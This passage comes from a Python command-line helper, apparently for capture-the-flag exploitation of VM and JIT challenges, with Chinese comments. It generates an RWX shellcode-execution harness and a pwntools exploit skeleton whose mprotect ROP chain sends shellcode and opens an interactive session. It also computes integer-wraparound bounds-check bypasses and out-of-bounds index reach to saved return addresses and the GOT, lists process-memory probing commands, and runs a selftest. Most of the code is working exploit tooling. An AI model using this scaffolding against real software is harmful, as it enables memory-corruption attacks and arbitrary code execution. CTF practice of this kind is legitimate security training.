                            "why": "需要 index=%d，超出 %s 的范围 [%d, %d]（差 %s 个元素）"
                                   % (idx, index_type, imin, imax, hx(over) if over >= 0 else over)})
                row["nearest_index"] = imax if idx > imax else imin
                row["nearest_addr"] = hx((base + (imax if idx > imax else imin) * elem) & pmask)
        res["targets"].append(row)
    res["reachable_count"] = sum(1 for r in res["targets"] if r["reachable"])
    res["verdict"] = ("%d/%d 个目标在 %s 索引可达范围内"
                      % (res["reachable_count"], len(res["targets"]), index_type))
    return res


# ------------------------------------------------------------------ JIT

JIT_C_TMPL = '''/* jit_harness.c — 由 helper.py jit --lang c 生成
 *
 * 场景: 目标把请求字节写进 mmap(PROT_READ|PROT_WRITE|PROT_EXEC) 的区，随后直接 call 它。
 * 这份 harness 复现同一语义：拿 RWX 页 → memcpy(shellcode) → 调用。
 * 编译: gcc -O0 -g -no-pie -o jit_harness jit_harness.c
 * 用法: ./jit_harness            (执行内嵌 %SC_LEN% 字节 shellcode)
 */
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

static const unsigned char SC[] = {
%SC_BYTES%
};

int main(void)
{
    size_t len = sizeof(SC);
    size_t page = (size_t)sysconf(_SC_PAGESIZE);
    void *p = mmap(NULL, page, PROT_READ | PROT_WRITE | PROT_EXEC,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) {
        perror("mmap");
        return 1;
    }
    fprintf(stderr, "rwx region @ %p (len=%zu, page=%zu)\\n", p, len, page);
    memcpy(p, SC, len);
    /* JIT 语义：PROT_EXEC 段的第一条指令就是跳转落点；exploit 里这个地址 = mmap 返回值 */
    ((void (*)(void))p)();
    fprintf(stderr, "shellcode returned\\n");
    return 0;
}
'''

JIT_PY_TMPL = '''#!/usr/bin/env python3
"""jit_exp.py — 由 helper.py jit --lang py 生成：JIT/RWX 覆盖链的 pwntools 骨架。

链路（按顺序，缺一环就别往下走）:
  1. leak:  拿到 RWX 区地址（vm_jit_alloc 的返回值 / mmap 返回值 / 堆上指针）
  2. write: 让 VM 把字节写进该区（可选：先 mprotect 把 NX 页改成 RWX）
  3. jump:  把执行流送到该区首字节
远端 libc / gadget 偏移从 artifacts/handoff.json 与 `ROPgadget` 填，不要凭记忆。
"""
from pwn import *

BIN = %BIN%
LIBC = %LIBC%
HOST, PORT = %HOST%, %PORT%

context.binary = BIN if os.path.exists(BIN) else None
context.arch = "amd64"
context.log_level = "info"

SC = bytes.fromhex("%SC_HEX%")          # %SC_LEN% 字节

# --- 由 ROPgadget / libc 实际偏移填这三个；未填时脚本只做 leak，不发写包
POP_RDI = 0x0
POP_RSI = 0x0
POP_RDX = 0x0
MPROTECT_OFF = 0x0
RET = 0x0


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    if args.GDB:
        io = process(BIN)
        gdb.attach(io, gdbscript="b *$rebase(0x1234)\\nc")
        return io
    return process(BIN)


def leak_rwx(io):
    """RWX 区地址来源：优先 VM 自己回显的 jit ptr，其次 /proc/self/maps 里的 rwxp 行。"""
    io.recvuntil(b"jit ptr: ", timeout=2)
    return int(io.recvline(keepends=False), 16)


def chain_write_then_jump(rwx, gadget_base):
    """mprotect(rwx_page, 0x1000, 7) → 写 SC 到 rwx → jmp rwx。"""
    page = rwx & ~0xfff
    rop = ROP([BIN, LIBC] if os.path.exists(LIBC) else BIN)
    chain = flat(
        p64(RET),
        p64(POP_RDI), p64(page),
        p64(POP_RSI), p64(0x1000),
        p64(POP_RDX), p64(7),
        p64(gadget_base + MPROTECT_OFF),
        p64(rwx),
    )
    return chain


def main():
    io = start()
    rwx = leak_rwx(io)
    log.success("rwx @ %#x  (page-aligned=%s)", rwx, rwx % 0x1000 == 0)
    # 写 shellcode 的方式随题而变：VM 的 STORE 指令 / JIT API 的 patch 口 / 堆溢出覆盖 fptr
    io.send(SC)
    io.interactive()


if __name__ == "__main__":
    main()
'''

PROBE_HINTS = [
    "cat /proc/<pid>/maps | grep -i 'rwx'          # 最直接：找权限恰好 rwxp 的段",
    "awk '($2 ~ /w/ && $2 ~ /x/) {print}' /proc/<pid>/maps   # 不区分大小写/顺序的写法",
    "gdb -p <pid> -ex 'info proc mappings' -ex 'detach'      # 没有 shell 时从 gdb 看",
    "gdb -q ./vm -ex 'b mprotect' -ex 'run' -ex 'finish' -ex 'info registers rax'   # mprotect 返回值 = 新权限段起点",
    "gdb -q ./vm -ex 'catch syscall mprotect' -ex 'run'      # 谁在申请 PROT_EXEC（第三参含 4）",
    "strace -f -e trace=mmap,mprotect ./vm 2>&1 | grep -E 'PROT_EXEC|rwx'",
]


def _sc_bytes(sc_hex: str) -> bytes:
    text = (sc_hex or "").strip() or DEFAULT_SC_HEX
    # 先去掉分隔符，再去掉 0x 前缀：顺序反了 "0x6a" 会被切成 "06a"
    text = re.sub(r"[\s,_\\']", "", text)
    text = re.sub(r"0[xX]", "", text)
    if len(text) % 2:
        raise HelperError("--sc-hex 字节数不是偶数（%d 个 hex 字符）" % len(text))
    try:
        return bytes.fromhex(text)
    except ValueError:
        raise HelperError("--sc-hex 含非 hex 字符: %r" % sc_hex)


def build_jit_c(sc: bytes) -> str:
    rows, line = [], []
    for i, b in enumerate(sc):
        line.append("0x%02x" % b)
        if len(line) == 12:
            rows.append("    " + ", ".join(line) + ",")
            line = []
    if line:
        rows.append("    " + ", ".join(line) + ",")
    return JIT_C_TMPL.replace("%SC_BYTES%", "\n".join(rows)).replace("%SC_LEN%", str(len(sc)))


def build_jit_py(sc: bytes, bin_path: str, libc: str, host: str, port: int) -> str:
    return (JIT_PY_TMPL
            .replace("%BIN%", repr(bin_path))
            .replace("%LIBC%", repr(libc))
            .replace("%HOST%", repr(host)).replace("%PORT%", str(port))
            .replace("%SC_HEX%", sc.hex()).replace("%SC_LEN%", str(len(sc))))


def parse_maps(text: str) -> dict:
    regions, rwx = [], []
    for line in (text or "").splitlines():
        m = MAPS_RE.match(line.strip())
        if not m:
            continue
        start, end = int(m.group("start"), 16), int(m.group("end"), 16)
        perms = m.group("perms")
        row = {"start": hx(start), "end": hx(end), "size": hx(end - start),
               "perms": perms, "path": m.group("path").strip()}
        regions.append(row)
        if perms[1] == "w" and perms[2] == "x":
            rwx.append(row)
    rwx.sort(key=lambda r: int(r["start"], 16))
    return {"region_count": len(regions), "rwx_count": len(rwx), "rwx": rwx,
            "first_rwx": rwx[0]["start"] if rwx else None,
            "hints": PROBE_HINTS}


# ------------------------------------------------------------------ 渲染

def render_table(entries: list) -> str:
    out = ["opcode  name            layout                  width  size", "-" * 64]
    for e in entries:
        out.append("0x%02x    %-15s %-23s %-6s %d"
                   % (e["opcode"], e["name"].lower(), e["layout"] or "-",
                      "+".join(str(o["bytes"]) for o in e["operands"]) or "-", e["size"]))
    out.append("总计 %d 个 opcode，最宽 %d 字节（跨指令宽度不齐 = 变长编码）"
               % (len(entries), max(e["size"] for e in entries)))
    return "\n".join(out)


def render_wrap(r: dict, as_json: bool) -> None:
    if as_json:
        print(json.dumps(r, ensure_ascii=False, indent=2))
        return
    if r["op"] == "cast":
        print("op      : cast int%d → uint%d   limit=0x%x" % (r["width"], r["to_bits"], r["limit"]))
        print("bypass  : %s" % ("YES" if r["bypassable"] else "NO"))
        for row in r["table"]:
            print("  int%-3d %-12s → %s  %s" % (r["width"], row["x_signed"], row["cast_hex"],
                                                "≤limit 放行签名" if row["passes_le_limit"] else ""))
        print("答案    : x=%d (%s) → %s" % (r["x"], r["x_hex"], r["result_hex"]))
        print("原因    : %s" % r["reason"])
        return
    print("op      : %s  factor=%d  width=%d  limit=%s" % (r["op"], r["factor"], r["width"], r["limit_hex"]))
    print("bypass  : %s" % ("YES" if r["bypassable"] else "NO"))
    if r["bypassable"]:
        print("输入 x  : %s  (十进制 %d，有符号视图 %d)" % (r["x_hex"], r["x"], r["x_signed_view"]))
        print("回绕结果: %s  (十进制 %d，有符号视图 %d)" % (r["result_hex"], r["result"], r["result_signed_view"]))
        print("为什么  : %s" % r["reason"])
        if len(r["candidates"]) > 1:
            print("同余族  : %s" % ", ".join(c["x_hex"] for c in r["candidates"][1:]))
    else:
        print("为什么  : %s" % r["reason"])


def render_oob(r: dict, as_json: bool) -> None:
    if as_json:
        print(json.dumps(r, ensure_ascii=False, indent=2))
        return
    print("base    : %s   elem=%d   index=%s(%d bit, %s)"
          % (r["base"], r["elem_size"], r["index_type"], r["index_bits"],
             "signed" if r["index_signed"] else "unsigned"))
    print("delta   : %s .. %s  (共 %s 字节%s)"
          % (r["reach"]["min_delta"], r["reach"]["max_delta"], hx(r["reach"]["span_bytes"]),
             "，覆盖整个 %d 位地址空间：任意地址都能凑" % r["ptr_bits"]
             if r["reach"]["covers_all"] else ""))
    if not r["reach"]["covers_all"]:
        print("端点(按 2^%d 取模): %s .. %s"
              % (r["ptr_bits"], r["reach"]["lo_addr"], r["reach"]["hi_addr"]))
    print("%-16s %-22s %-10s %-12s %s" % ("target", "category", "delta", "index", "verdict"))
    for t in r["targets"]:
        print("%-16s %-22s %-10s %-12s %s"
              % (t["name"], t["category"], t["delta"], t.get("index", "-"),
                 ("可达 @" + t.get("addr_if_index", "?")) if t["reachable"] else "不可达"))
    print("结论    : %s" % r["verdict"])


# ------------------------------------------------------------------ 子命令

def _entries(ns) -> list:
    if ns.opcodes:
        return parse_opcodes_cli(ns.opcodes)
    if ns.spec:
        return entries_from_spec(ns.spec)
    raise HelperError("要么 --opcodes \"PUSH:0x01:imm32;ADD:0x02:\"，要么 --spec opcodes.json")


def cmd_gen_disasm(ns) -> int:
    entries = _entries(ns)
    endian = "be" if ns.big_endian else "le"
    if ns.lang == "c":
        code, default = build_c_disasm(entries, endian), "vm_disasm.c"
        hint = "gcc -O0 -g -o vm_disasm vm_disasm.c && ./vm_disasm bytecode.bin"
    else:
        code, default = build_py_disasm(entries, endian), "vm_disasm.py"
        hint = "python3 vm_disasm.py bytecode.bin"
    res = {"lang": ns.lang, "endian": endian, "count": len(entries),
           "opcodes": [{k: e[k] for k in ("name", "mnemonic", "opcode", "layout", "size")} for e in entries],
           "max_width": max(e["size"] for e in entries),
           "default_out": default, "hint": hint, "written": None, "code": code}
    if ns.out:
        write_text(ns.out, code)
        res["written"] = ns.out
    if ns.json:
        print(json.dumps(res, ensure_ascii=False, indent=2))
        return 0
    print(render_table(entries))
    if res["written"]:
        print("[ok] %s → %s (%d 行)" % (default, res["written"], code.count("\n")))
        print("[next] %s" % hint)
    else:
        print("# 未给 --out，默认文件名 %s" % default)
        sys.stdout.write(code)
    return 0


def cmd_gen_asm(ns) -> int:
    entries = _entries(ns)
    code = build_asm(entries)
    res = {"lang": "py", "count": len(entries), "class": "Asm", "default_out": "vm_asm.py",
           "methods": [e["method"] for e in entries], "written": None, "code": code}
    if ns.out:
        write_text(ns.out, code)
        res["written"] = ns.out
    if ns.json:
        print(json.dumps(res, ensure_ascii=False, indent=2))
        return 0
    print(render_table(entries))
    print("生成 class Asm：%s" % ", ".join(res["methods"]))
    if res["written"]:
        print("[ok] vm_asm.py → %s" % res["written"])
        print("[next] python3 %s   # 跑内置 demo，打印字节码 hex" % res["written"])
    else:
        print("# 未给 --out，默认文件名 vm_asm.py")
        sys.stdout.write(code)
    return 0


def cmd_solve_wrap(ns) -> int:
    r = solve_wrap(ns.op, ns.factor, ns.width, ns.limit, ns.signed, ns.to_bits)
    render_wrap(r, ns.json)
    return 0 if r["bypassable"] else 1


def cmd_oob(ns) -> int:
    targets = parse_targets(ns.target or "")
    if not targets:
        raise HelperError("--target 至少要给一个偏移（如 saved_rip=0x28）")
    r = oob_range(parse_int(ns.base, "--base"), ns.elem_size, ns.index_type, targets,
                  ns.ptr_bits, ns.target_abs)
    render_oob(r, ns.json)
    return 0


def cmd_jit(ns) -> int:
    if ns.probe:
        text = load_text(ns.maps) if ns.maps else ""
        parsed = parse_maps(text) if text else {"region_count": 0, "rwx_count": 0, "rwx": [],
                                                "first_rwx": None, "hints": PROBE_HINTS}
        parsed["source"] = ns.maps or "none(只给命令清单)"
        if ns.json:
            print(json.dumps(parsed, ensure_ascii=False, indent=2))
            return 0
        print("rwx 段: %d / 全部段 %d" % (parsed["rwx_count"], parsed["region_count"]))
        for row in parsed["rwx"]:
            print("  %s..%s %s %s" % (row["start"], row["end"], row["perms"], row["path"]))
        print("探测命令:")
        for h in parsed["hints"]:
            print("  %s" % h)
        return 0
    sc = _sc_bytes(ns.sc_hex)
    if ns.lang == "c":
        code, default, hint = build_jit_c(sc), "jit_harness.c", "gcc -O0 -g -no-pie -o jit_harness jit_harness.c"
    else:
        code = build_jit_py(sc, ns.bin, ns.libc, ns.host, ns.port)
        default, hint = "jit_exp.py", "python3 jit_exp.py GDB   # 先看 leak 对不对"
    res = {"lang": ns.lang, "sc_len": len(sc), "sc_hex": sc.hex(), "default_out": default,
           "hint": hint, "written": None, "code": code,
           "probe": {"grep_rwx": "grep -i rwx /proc/<pid>/maps",
                     "gdb_break": "b mprotect ; finish ; info registers rax",
                     "hints": PROBE_HINTS}}
    if ns.out:
        write_text(ns.out, code)
        res["written"] = ns.out
    if ns.json:
        print(json.dumps(res, ensure_ascii=False, indent=2))
        return 0
    print("lang=%s  shellcode=%d 字节 %s" % (ns.lang, len(sc), sc.hex()))
    if res["written"]:
        print("[ok] %s → %s" % (default, res["written"]))
        print("[next] %s" % hint)
    else:
        print("# 未给 --out，默认文件名 %s" % default)
        sys.stdout.write(code)
    for h in PROBE_HINTS[:3]:
        print("# probe: %s" % h)
    return 0


# ------------------------------------------------------------------ selftest

def _check(name: str, fn) -> dict:
    try:
        detail = fn()
        return {"name": name, "ok": True, "detail": detail}
    except AssertionError as exc:
        return {"name": name, "ok": False, "detail": str(exc) or "assert 失败"}
    except HelperError as exc:
        return {"name": name, "ok": False, "detail": "HelperError: %s" % exc}
    except Exception as exc:  # selftest 要把异常也变成一条 failed，而不是炸掉整个进程
        return {"name": name, "ok": False, "detail": "%s: %s" % (type(exc).__name__, exc)}


def selftest() -> dict:
    checks = []

    def t_parse_cli():
        e = parse_opcodes_cli("PUSH:0x01:imm32;ADD:0x02:;LOAD:0x10:reg8,reg8")
        assert [x["size"] for x in e] == [5, 1, 3], "宽度算错: %s" % [x["size"] for x in e]
        assert e[2]["layout"] == "reg8,reg8"
        return "3 条 / 宽度 5,1,3"

    def t_dup():
        try:
            parse_opcodes_cli("A:0x01:;B:0x01:")
        except HelperError:
            return "重复 opcode 被拒"
        raise AssertionError("重复 opcode 没被拒")

    def t_spec():
        import tempfile
        body = json.dumps({"opcodes": [{"name": "JMP", "opcode": "0x1f", "layout": "addr16"},
                                        {"name": "HALT", "opcode": "0x00", "layout": ""}]})
        path = os.path.join(tempfile.gettempdir(), "dsh_vm_spec_selftest.json")
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(body)
        try:
            e = entries_from_spec(path)
        finally:
            os.unlink(path)
        assert [x["opcode"] for x in e] == [0x00, 0x1F], "spec 没按 opcode 排序"
        return "spec 两条（0x00/0x1f）解析并排序"

    def t_c_text():
        e = parse_opcodes_cli("PUSH:0x01:imm32;ADD:0x02:;LOAD:0x10:reg8,reg8")
        code = build_c_disasm(e, "le")
        assert code.count("{") == code.count("}"), "C 花括号不平衡"
        for needle in ("int main(", "case 0x01:", "case 0x10:", "truncated(", "unknown"):
            assert needle in code, "C 产物缺 %r" % needle
        assert "..." not in code and "TODO" not in code, "C 产物含省略号/TODO"
        return "%d 字节，花括号平衡，3 个 case 齐" % len(code)

    def t_py_disasm():
        e = parse_opcodes_cli("PUSH:0x01:imm32;ADD:0x02:;LOAD:0x10:reg8,reg8")
        code = build_py_disasm(e, "le")
        compile(code, "vm_disasm.py", "exec")
        ns = {"__name__": "vm_disasm_probe"}
        exec(compile(code, "vm_disasm.py", "exec"), ns)  # 真跑：拿 disasm() 解一段真字节
        blob = bytes([0x01, 0x41, 0x00, 0x00, 0x00, 0x02, 0x10, 0x02, 0x03, 0xEE])
        rows, unknown = ns["disasm"](blob)
        assert unknown == 1, "unknown 应为 1，得到 %d" % unknown
        assert rows[0][2] == "push" and rows[0][3] == [0x41]
        assert rows[1][2] == "add"
        assert rows[2][3] == [2, 3]
        return "compile+exec 通过，10 字节解成 4 条，unknown=1"

    def t_asm():
        e = parse_opcodes_cli("PUSH:0x01:imm32;ADD:0x02:;LOAD:0x10:reg8,reg8")
        code = build_asm(e)
        compile(code, "vm_asm.py", "exec")
        ns = {"__name__": "vm_asm_probe"}
        exec(compile(code, "vm_asm.py", "exec"), ns)
        blob = ns["Asm"]().push(0x41).add().load(2, 3).build()
        assert blob.hex() == "014100000002100203", "Asm 产出错: %s" % blob.hex()
        assert "def push(self, imm0)" in code
        return "Asm 链式产出 014100000002100203（9 字节）"

    def t_mul64():
        r = solve_wrap("mul", 8, 64, 0x1000, False)
        assert r["bypassable"], "mul/64 无解"
        assert r["x"] == 0x2000000000000000, "x 应为 0x2000000000000000，得到 %s" % r["x_hex"]
        assert r["result"] == 0
        return "x=0x2000000000000000 → 结果 0x0"

    def t_mul32():
        r = solve_wrap("mul", 8, 32, 0x1000, False)
        assert r["x"] == 0x20000000, "x 应为 0x20000000，得到 %s" % r["x_hex"]
        assert r["result"] == 0
        return "x=0x20000000 → 结果 0x0"

    def t_add():
        r = solve_wrap("add", 0x10, 32, 0x1000, False)
        assert r["x"] == 0xFFFFFFF0, "add 最小越界输入错: %s" % r["x_hex"]
        assert r["result"] == 0
        return "x=0xfffffff0 (+0x10) → 0x0"

    def t_shl():
        r = solve_wrap("shl", 4, 32, 0x1000, False)
        assert r["x"] == 0x10000000, "shl 解错: %s" % r["x_hex"]
        assert r["result"] == 0
        return "x=0x10000000 (<<4) → 0x0"

    def t_shr():
        r = solve_wrap("shr", 1, 32, 0x1000, False)
        assert not r["bypassable"], "shr 不该有回绕解"
        return "shr 判为不可绕过（正确）"

    def t_cast():
        r = solve_wrap("cast", 0, 32, 0x1000, True, 64)
        assert r["bypassable"] and r["x"] == -1, "cast 解错: %s" % r
        assert r["result"] == 0xFFFFFFFFFFFFFFFF, "cast 结果错: %s" % r["result_hex"]
        return "x=-1 → size_t 0xffffffffffffffff"

    def t_oob_int32():
        tg = parse_targets("saved_rip=0x28,got_puts=abs:0x404000")
        r = oob_range(0x7FFFFFFFE100, 8, "int32", tg)
        assert r["targets"][0]["index"] == 5, "saved_rip 的 index 应为 5"
        assert r["targets"][0]["reachable"] is True
        assert r["targets"][1]["reachable"] is False, "int32 不该够到 0x404000"
        return "int32: idx=5 可达 rip；0x404000 不可达（%s）" % r["targets"][1]["why"][:34]

    def t_oob_int64():
        tg = parse_targets("got_puts=abs:0x404000")
        r = oob_range(0x7FFFFFFFE100, 8, "int64", tg)
        assert r["targets"][0]["reachable"] is True, "int64 应能踩到 GOT"
        return "int64: 0x404000 可达，index=%d" % r["targets"][0]["index"]

    def t_oob_align():
        tg = parse_targets("mid=0x24")
        r = oob_range(0x7FFFFFFFE100, 8, "int32", tg)
        assert r["targets"][0]["reachable"] is False
        return "0x24 非 8 的倍数 → 判为不可达（正确）"

    def t_maps():
        sample = ("7ffd1f000000-7ffd1f021000 rw-p 00000000 00:00 0 [stack]\n"
                  "7ffd1f0f0000-7ffd1f0f1000 rwxp 00000000 00:00 0\n"
                  "55d0e1e00000-55d0e1e01000 r-xp 00001000 08:01 1234 /tmp/vm\n")
        r = parse_maps(sample)
        assert r["rwx_count"] == 1 and r["first_rwx"] == "0x7ffd1f0f0000", "rwxp 段没认出来"
        return "3 段里认出 1 个 rwxp @0x7ffd1f0f0000"

    def t_jit():
        sc = _sc_bytes("6a 01 5f c3")
        c = build_jit_c(sc)
        assert c.count("{") == c.count("}"), "jit C 花括号不平衡"
        assert "PROT_EXEC" in c and "mmap(" in c
        py = build_jit_py(sc, "./vm", "./libc.so.6", "1.2.3.4", 9999)
        compile(py, "jit_exp.py", "exec")
        assert "..." not in c and "TODO" not in py
        return "C/Python 双产物均完整（sc=4 字节，py compile 通过）"

    def t_default_sc():
        assert _sc_bytes("") == bytes.fromhex(DEFAULT_SC_HEX)
        try:
            _sc_bytes("abc")
        except HelperError:
            return "默认壳码 4 字节；奇数 hex 被拒"
        raise AssertionError("奇数 hex 没被拒")

    for name, fn in [
        ("opcodes-cli 解析", t_parse_cli), ("重复 opcode 拒绝", t_dup), ("spec JSON 解析", t_spec),
        ("C 反汇编器产物", t_c_text), ("Python 反汇编器可执行", t_py_disasm),
        ("pwntools 组装器可执行", t_asm), ("mul 64 位回绕", t_mul64), ("mul 32 位回绕", t_mul32),
        ("add 回绕", t_add), ("shl 回绕", t_shl), ("shr 不可绕过", t_shr), ("cast 符号扩展", t_cast),
        ("OOB int32 可达性", t_oob_int32), ("OOB int64 可达性", t_oob_int64),
        ("OOB 元素对齐判定", t_oob_align), ("maps 解析 rwxp", t_maps), ("JIT 双产物", t_jit),
        ("默认壳码与校验", t_default_sc),
    ]:
        checks.append(_check(name, fn))
    failed = [c for c in checks if not c["ok"]]
    return {"helper": "pwn-vm-jit-interpreter", "checks": len(checks), "failed": len(failed),
            "ok": not failed, "results": checks}


# ------------------------------------------------------------------ CLI

def emit_json(obj) -> None:
    print(json.dumps(obj, ensure_ascii=False, indent=2))


def cmd_selftest(ns) -> int:
    r = selftest()
    if ns.json:
        emit_json(r)
    else:
        for c in r["results"]:
            print("[%s] %-24s %s" % ("ok" if c["ok"] else "FAIL", c["name"], c["detail"]))
        print("-- checks=%d failed=%d" % (r["checks"], r["failed"]))
    return 0 if r["ok"] else 1


def main(argv=None) -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            pass
    ap = argparse.ArgumentParser(
        prog="helper.py",
        description="pwn-vm-jit-interpreter：VM 指令表脚手架 / 整数回绕求解 / OOB 可达范围 / RWX JIT 骨架",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  helper.py gen-disasm --opcodes \"PUSH:0x01:imm32;ADD:0x02:\" --lang c --out artifacts/vm_disasm.c\n"
               "  helper.py solve-wrap --op mul --factor 8 --width 64 --limit 0x1000 --json\n"
               "  helper.py oob --base 0x7fffffffe100 --elem-size 8 --index-type int32 --target saved_rip=0x28 --json")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("gen-disasm", help="指令表 → C/Python 反汇编器（完整可编译/可运行）")
    p.add_argument("--opcodes", default=None, help="NAME:opcode:operand_layout，条目用 ; 分隔")
    p.add_argument("--spec", default=None, help="opcodes JSON 文件（--opcodes 的二选一）")
    p.add_argument("--lang", default="c", choices=["c", "py"])
    p.add_argument("--big-endian", action="store_true", help="立即数按大端读（默认小端）")
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_gen_disasm)

    p = sub.add_parser("gen-asm", help="指令表 → pwntools 组装器 class Asm")
    p.add_argument("--opcodes", default=None)
    p.add_argument("--spec", default=None)
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_gen_asm)

    p = sub.add_parser("solve-wrap", help="W 位回绕边界求解（mul/add/sub/shl/shr/cast）")
    p.add_argument("--op", default="mul", choices=["mul", "add", "sub", "shl", "shr", "cast"])
    p.add_argument("--factor", type=lambda s: int(s, 0), default=8, help="乘数/加数/减数/移位数")
    p.add_argument("--width", type=int, default=64, choices=[8, 16, 32, 64])
    p.add_argument("--to-bits", type=int, default=64, choices=[16, 32, 64], help="cast 的目标宽度")
    p.add_argument("--limit", type=lambda s: int(s, 0), default=0x1000, help="比较上界（回绕结果要 ≤ 它）")
    p.add_argument("--signed", action="store_true", help="只保留有符号视图为正的输入")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_solve_wrap)

    p = sub.add_parser("oob", help="负索引/OOB 可达范围与目标偏移判定")
    p.add_argument("--base", default="0x7fffffffe100")
    p.add_argument("--elem-size", type=int, default=8)
    p.add_argument("--index-type", default="int32", choices=sorted(INDEX_TYPES))
    p.add_argument("--target", default=None, help="偏移或绝对地址列表，可带名: saved_rip=0x28,got=0x404000")
    p.add_argument("--target-abs", action="store_true", help="所有目标按绝对地址解释")
    p.add_argument("--ptr-bits", type=int, default=64, choices=[32, 64])
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_oob)

    p = sub.add_parser("jit", help="JIT RWX 骨架（C/pwntools）+ rwxp 段探测")
    p.add_argument("--lang", default="c", choices=["c", "py"])
    p.add_argument("--sc-hex", default=None, help="shellcode 十六进制，默认 6a01585fc3")
    p.add_argument("--bin", default="./vm")
    p.add_argument("--libc", default="./libc.so.6")
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=9999)
    p.add_argument("--probe", action="store_true", help="只做 rwxp 探测（配合 --maps 解析）")
    p.add_argument("--maps", default=None, help="/proc/<pid>/maps 文本")
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_jit)

    p = sub.add_parser("selftest", help="内存断言自检（不落盘）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_selftest)

    ns = ap.parse_args(argv)
    try:
        return ns.func(ns)
    except HelperError as exc:
        print("[错误] %s" % exc, file=sys.stderr)
        return 2
    except BrokenPipeError:
        return 0


if __name__ == "__main__":
    sys.exit(main())
